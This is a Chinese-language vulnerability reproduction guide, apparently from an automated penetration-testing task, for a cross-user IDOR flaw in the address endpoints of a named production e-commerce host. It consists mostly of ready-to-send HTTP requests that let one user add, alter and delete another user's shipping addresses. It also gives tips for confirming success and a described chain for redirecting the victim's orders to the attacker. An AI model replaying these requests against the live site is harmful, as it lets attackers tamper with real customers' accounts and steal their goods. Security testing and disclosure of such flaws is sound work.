# nanac /userAddress/save 与 /userAddress/del/{id} 跨用户增改删收货地址（IDOR）

## 前置条件
- 目标可达，能登录拿到普通用户 Bearer accessToken（admin=false 即可）
- 两个普通账号：A（攻击者）、B（受害者），各持自己的 token
- 请求体字段取自生产前端 chunk 7041.146a515e.js；结算页 chunk 2017.8f72a970.js 以默认地址生成下单 addressId
- 凭证（token/uuid 等）按实际替换，报告与库中不落原值

## 接口与字段
```
POST /userAddress/save        Content-Type: application/json
{"id":"<可选，带 id 即编辑>","userId":"<目标 uid>","provinceName":"","cityName":"",
 "districtName":"","districtId":"","def":true,"name":"","phone":"","address":""}

POST /userAddress/del/{id}    空体
GET  /userAddress/get/{id}
POST /userAddress/all         {"page":0,"size":10,"query":{"del":false,"userId":"<uid>"}}
```

## 复现步骤（对账闭环）
1) **建立基线**（B 的 token）
```http
POST /userAddress/all HTTP/1.1
Host: nanac.memenana.com
Authorization: Bearer <B token>
Content-Type: application/json

{"page":0,"size":5,"query":{"del":false,"userId":"<B uid>"}}
```
记 totalElements（本次基线为 0，之后出现的记录只能来自 A 写入）。

2) **跨用户新增**（A 的 token，body 写 B 的 uid）
```http
POST /userAddress/save HTTP/1.1
Host: nanac.memenana.com
Authorization: Bearer <A token>
Content-Type: application/json

{"userId":"<B uid>","provinceName":"江苏省","cityName":"连云港市","districtName":"海州区",
 "districtId":"320706","def":true,"name":"MARK","phone":"139...","address":"MARK-UNIQ"}
```
→ 200，回显 `{"id":"<新 id>","userId":"<B uid>","def":true}`（userId 已是受害者）。

3) **判据：受害者自己回读**（B 的 token）
```http
POST /userAddress/all  body {"page":0,"size":10,"query":{"del":false,"userId":"<B uid>"}}
GET  /userAddress/get/<新 id>
```
→ 读到 A 写入的唯一标记记录，判据成立。

4) **翻转默认地址标记**（A 的 token，带 id 编辑）
```http
POST /userAddress/save
{"id":"<B 的地址 id>","userId":"<B uid>","def":false, ...其余字段同前}
```
→ 200 def=false；B 自查该条 def 由 true 变 false（可再把另一条置 true）。

5) **跨用户软删除**（A 的 token）
```http
POST /userAddress/del/<B 的地址 id> HTTP/1.1
Host: nanac.memenana.com
Authorization: Bearer <A token>
Content-Length: 0
```
→ 200、Content-Length: 0，响应头 `x-uid: <A uid>`；B 自查 del:false 列表减少、del:true 出现 `{"id":"<该 id>","del":true}`。

6) **存在性对照**：A 调 `POST /userAddress/del/999999999999` → 同样 200 空体，证明删除接口连 id 存在性都不校验。

## 判定要点
| 现象 | 含义 |
|---|---|
| save 200 且回显 userId=受害者 uid | body 里的 userId 被直接信任 |
| 受害者本人 token 能读回写入记录 | 跨用户写入成立（最强闭环） |
| del 200 空体 + 受害者 del:true 出现 | 跨用户软删除成立 |
| 不存在 id 也 200 空体 | 删除无存在性/归属校验 |
| 无 token → 401 / 845B 统一鉴权页 | 缺陷仅存在于登录用户之间，非匿名 |

## 失败常见原因
- 只发 save 看 200 就下结论：必须用受害者自己的 token 回读，排除"写进了自己名下"。
- 用响应头 X-Uid 判断归属：它恒为调用者 uid，不是被写对象。
- 拿 del 的 200 当成功证明：软删除且不校验存在性，200 不代表打中了目标；要靠受害者 del:true 列表对账。
- 请求体字段/层级猜错（Jackson PageQuery 结构）：从生产 chunk 取原文。

## 危害链
改受害者 def=true 默认地址 → 结算页据此生成 addressId 下单 → 货物发往攻击者地址；与跨用户代付类漏洞可拼成劫货链。

## 原始报文
/opt/artex/data/tasks/222/i18618/（save_a2b.out、b_after_save.json、b_get_56261953.json、b_after_def2.json、b_after_del.json、b_del_true.json、SUMMARY.md）
